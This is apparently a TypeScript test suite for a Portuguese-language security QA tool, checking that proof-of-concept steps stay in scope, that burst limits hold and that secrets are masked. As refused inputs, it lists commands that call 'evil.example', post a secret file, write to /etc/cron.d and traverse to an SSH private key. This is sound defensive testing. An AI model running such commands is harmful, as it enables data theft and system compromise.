import assert from 'node:assert/strict'
import test from 'node:test'

import { parseFindings } from '../../src/contracts/security.js'
import { burstLimit, parseBurstSpec, runBurst } from '../../src/modules/security/burst.js'
import { explainVector } from '../../src/modules/security/cvss.js'
import { hasLiteralSecret, maskSecrets } from '../../src/modules/security/mask.js'
import { pocProblems } from '../../src/modules/security/poc.js'
import { fillFindings } from '../../src/modules/security/report/defaults.js'
import { anchor } from '../../src/modules/security/report/html.js'
import { renderReport } from '../../src/modules/security/report/render.js'
import {
  exclusionPaths,
  exclusionPatterns,
  missionProblems,
} from '../../src/modules/security/scope.js'
import { baseMission, NOW } from '../support/security-fixtures.js'

function problems(
  steps: unknown[],
  extra: { preparacao?: unknown; arquivos?: unknown[] } = {},
): string {
  const mission = baseMission()
  const input = {
    ...(extra.preparacao ? { preparacao: extra.preparacao } : {}),
    achados: [
      {
        id: 'F1',
        titulo: 't',
        severidade: 'baixa',
        confianca: 'provavel',
        resumo: 'a',
        impacto: 'b',
        evidencia: 'c',
        poc: {
          passos: steps,
          corrigido: 'y',
          restauracao: 'curl -s -X DELETE $BASE/a/1',
          arquivos: extra.arquivos ?? [],
        },
      },
    ],
  }
  const context = { mission, executions: [], candidateCount: 0, now: NOW, sources: ['/src/app'] }
  return pocProblems(parseFindings(fillFindings(input, context)), mission).join(' | ')
}

const step = (comando: string) => [{ comando, esperado: 'x' }]

test('the target guard follows variables in order of definition and splits statements', () => {
  assert.equal(problems(step('BASE=http://127.0.0.1:8088; curl -s "$BASE/y"')), '')
  assert.match(problems(step('BASE=http://evil.example; curl -s "$BASE/y"')), /fora do escopo/)
  assert.match(problems(step('U=http://evil.example && curl -s "$U/y"')), /fora do escopo/)
  assert.equal(problems(step('curl -s $BASE/a || curl -s $BASE/b | head -c 10')), '')
  assert.match(problems(step('echo $(curl -s http://evil.example/x)')), /fora do escopo/)
  assert.match(problems(step('echo `curl -s http://evil.example/x`')), /fora do escopo/)
})

test('the target guard covers bypass forms', () => {
  const refused = [
    'curl --url=http://evil.example/x',
    'bash -c "curl -s http://evil.example/x"',
    'python3 -c "import urllib.request as u; u.urlopen(\'http://evil.example/\')"',
    'node -e "fetch(\'http://evil.example/\')"',
    'curl -x http://127.0.0.1:9 $BASE/x',
    'curl -L $BASE/x',
    'curl -s intranet/admin',
    'curl -s redis:6379',
    'echo /x | xargs curl',
    'curl -s -d @secret.txt $BASE/x',
    'curl -s -o /etc/cron.d/x $BASE/x',
    'git clone http://evil.example/r.git',
    'dig evil.example',
    'ping evil.example',
    'curl -s -H "X: 1"',
    'curl -s "$BASE/f?name=../../.ssh/id_ed25519"',
  ]
  for (const command of refused) assert.notEqual(problems(step(command)), '', command)
  assert.equal(problems(step('curl -sL --max-redirs 0 $BASE/x')), '')
  assert.equal(problems(step('curl -s --max-time 5 $BASE/x -o /dev/null')), '')
})

test('preparation variables, files and proof files are checked too', () => {
  const evil = (bash: string) => ({
    variaveis: [{ nome: 'T', descricao: 'd', bash, powershell: '$T = 1' }],
  })
  assert.match(
    problems(step('curl -s $BASE/x'), { preparacao: evil('T=$(curl -s http://evil.example/t)') }),
    /preparacao T/,
  )
  assert.match(
    problems(step('curl -s $BASE/x'), {
      preparacao: { arquivos: [{ nome: 'a.sh', conteudo: 'curl http://evil.example/' }] },
    }),
    /a\.sh/,
  )
  assert.match(
    problems(step('bash run.sh'), {
      arquivos: [{ nome: 'run.sh', conteudo: 'curl http://evil.example/' }],
    }),
    /fora do escopo/,
  )
  assert.match(
    problems(step('node poc.js'), {
      arquivos: [{ nome: 'poc.js', conteudo: "fetch('http://evil.example/x')" }],
    }),
    /cálculo local/,
  )
})

test('all problems are reported together, and common false positives pass', () => {
  const message = problems([
    { comando: 'curl -s $BASE/a/<id>', esperado: 'x' },
    { comando: 'curl -s http://evil.example/', esperado: 'x' },
  ])
  assert.match(message, /passo 1/)
  assert.match(message, /passo 2/)
  const fine = [
    "grep -rn 'process.env' $FONTES/src",
    'curl -s $BASE/x --dump-header /dev/null',
    'curl -s -X POST $BASE/x -d \'{"a":"<b>x</b>"}\'',
    'curl -s $BASE/reverse-proxy/status',
    'curl -s $BASE/app.env.js',
  ]
  for (const command of fine) assert.equal(problems(step(command)), '', command)
})

test('rajada honors intensity, the mission limit and logs bursts', async () => {
  const spec = parseBurstSpec({ url: 'http://127.0.0.1:8088/x', n: 30 })
  const passive = baseMission({ intensidade: 'passivo' })
  assert.throws(() => burstLimit(passive, spec), /exige intensidade/)
  const safe = baseMission({ intensidade: 'seguro' })
  assert.equal(burstLimit(safe, spec), 5)
  assert.throws(
    () => burstLimit(safe, parseBurstSpec({ url: 'http://127.0.0.1:8088/x', method: 'POST' })),
    /exige intensidade ativo/,
  )
  const active = baseMission({ intensidade: 'ativo', permite_ativo: true, rajada_max: 10 })
  assert.equal(burstLimit(active, spec), 10)
  await assert.rejects(runBurst(spec, active, { env: {} }), /excede o limite/)
  assert.throws(() => parseBurstSpec({ url: 'http://x/', n: 2.5 }), /inteiro/)
  const named = parseBurstSpec({ url: 'http://127.0.0.1:8088/$HIDDEN', n: 1 })
  await assert.rejects(runBurst(named, active, { env: { HIDDEN: 'x' } }), /não está em "variaveis"/)
})

test('exclusions reach crawlers as host-independent regexes', () => {
  const mission = baseMission({ exclusoes: ['/admin', 'http://127.0.0.1:8088/private/'] })
  assert.deepEqual(exclusionPaths(mission), ['/admin', '/private'])
  for (const pattern of exclusionPatterns(mission))
    assert.ok(
      new RegExp(pattern.replace('(?i)', ''), 'i').test('http://app:8080' + '/admin/x') ||
        new RegExp(pattern.replace('(?i)', ''), 'i').test('http://app:8080/private/x'),
    )
})

test('secrets in cookies and basic auth are masked and refused as literals', () => {
  assert.doesNotMatch(maskSecrets('Cookie: session=abcdef123456789'), /abcdef123456789/)
  assert.doesNotMatch(maskSecrets('curl -u admin:hunter2pass http://x'), /hunter2pass/)
  assert.ok(hasLiteralSecret('curl -H "Cookie: sid=abcdef123456789" http://x'))
  assert.ok(!hasLiteralSecret('curl -H "Cookie: sid=$SID" http://x'))
})

test('report explains severity in plain Portuguese and renders optional pieces', () => {
  assert.match(explainVector('CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N').join(' '), /internet/)
  assert.notEqual(anchor('a_b'), anchor('a b'))
  const mission = baseMission()
  const html = renderReport(
    fillFindings(
      {
        preparacao: { variaveis: ['TOKEN => export TOKEN=$(curl -s $BASE/login)'] },
        achados: [
          {
            id: 'F1',
            titulo: 'Vazamento entre empresas',
            severidade: 'alta',
            confianca: 'confirmada',
            resumo: 'a',
            impacto: 'b',
            evidencia: 'c',
            cvss: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N',
            usos: ['src/a.js:10 - rota'],
            poc: {
              passos: ['qa seguranca rajada --missao m.json --pedido r.json => 200 x 1'],
              arquivos: [{ nome: 'r.json', conteudo: '{"url":"$BASE/x","n":3,"campos":["id"]}' }],
              restauracao: ['apague A', 'apague B'],
              corrigido: 'y',
            },
          },
        ],
      },
      { mission, executions: [], candidateCount: 0, now: NOW, sources: ['/src/app'] },
    ),
  )
  assert.match(html, /Gravidade alta porque/)
  assert.match(html, /Onde o código vulnerável é usado/)
  assert.match(html, /node rajada\.mjs/)
  assert.match(html, /Git Bash/)
  assert.match(html, /FONTES/)
  assert.match(html, /apague A\napague B/)
})

test('state-changing proofs need a restoration, and exclusions need a path or URL', async () => {
  const { pocProblems: guard } = await import('../../src/modules/security/poc.js')
  const mission = baseMission()
  const build = (poc: Record<string, unknown>) =>
    guard(
      parseFindings(
        fillFindings(
          {
            achados: [
              {
                id: 'F1',
                titulo: 't',
                severidade: 'baixa',
                confianca: 'provavel',
                resumo: 'a',
                impacto: 'b',
                evidencia: 'c',
                poc: {
                  passos: ['curl -s -X DELETE $BASE/a/1 => 204'],
                  corrigido: 'y',
                  ...poc,
                },
              },
            ],
          },
          { mission, executions: [], candidateCount: 0, now: NOW },
        ),
      ),
      mission,
    ).join(' | ')
  assert.match(build({}), /restauracao/)
  assert.match(build({ restauracao: 'recrie o registro pelo app' }), /executável/)
  assert.equal(build({ restauracao: 'curl -s -X DELETE $BASE/a/1' }), '')
  assert.equal(build({ sem_alteracao_persistente: 'o registro era de teste e some no reset' }), '')
  assert.match(missionProblemsFor({ exclusoes: ['admin'] }).join(' '), /não é um caminho/)
})

function missionProblemsFor(extra: Record<string, unknown>): string[] {
  return missionProblems({ ...baseMission(), ...extra }, NOW)
}

test('browser steps are checked and rendered as manual browser steps', () => {
  const mission = baseMission()
  const roteiro = { inicio: '$BASE/p?q=1', passos: [], variaveis: [] }
  const html = renderReport(
    fillFindings(
      {
        achados: [
          {
            id: 'F1',
            titulo: 'XSS',
            severidade: 'media',
            confianca: 'confirmada',
            resumo: 'a',
            impacto: 'b',
            evidencia: 'c',
            poc: {
              passos: [
                'qa seguranca navegador --missao m.json --roteiro r.json => alerta qa-xss-1',
              ],
              arquivos: [{ nome: 'r.json', conteudo: JSON.stringify(roteiro) }],
              corrigido: 'y',
            },
          },
        ],
      },
      { mission, executions: [], candidateCount: 0, now: NOW },
    ),
    { cap: 5, mutating: false },
  )
  assert.match(html, /No seu navegador/)
  assert.doesNotMatch(html, /navegador\.mjs|playwright/i)
})
